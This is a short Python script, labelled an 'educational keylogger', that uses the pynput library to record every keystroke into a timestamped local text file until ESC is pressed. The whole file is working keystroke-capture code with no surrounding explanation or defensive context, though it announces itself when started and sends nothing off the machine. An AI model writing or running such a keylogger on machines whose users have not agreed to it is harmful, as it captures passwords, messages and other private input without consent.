from pynput import keyboard
import datetime

log_file = f"keylog_{datetime.datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char}")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"[{key.name}]")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False

print("Educational keylogger started. Press ESC to stop.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
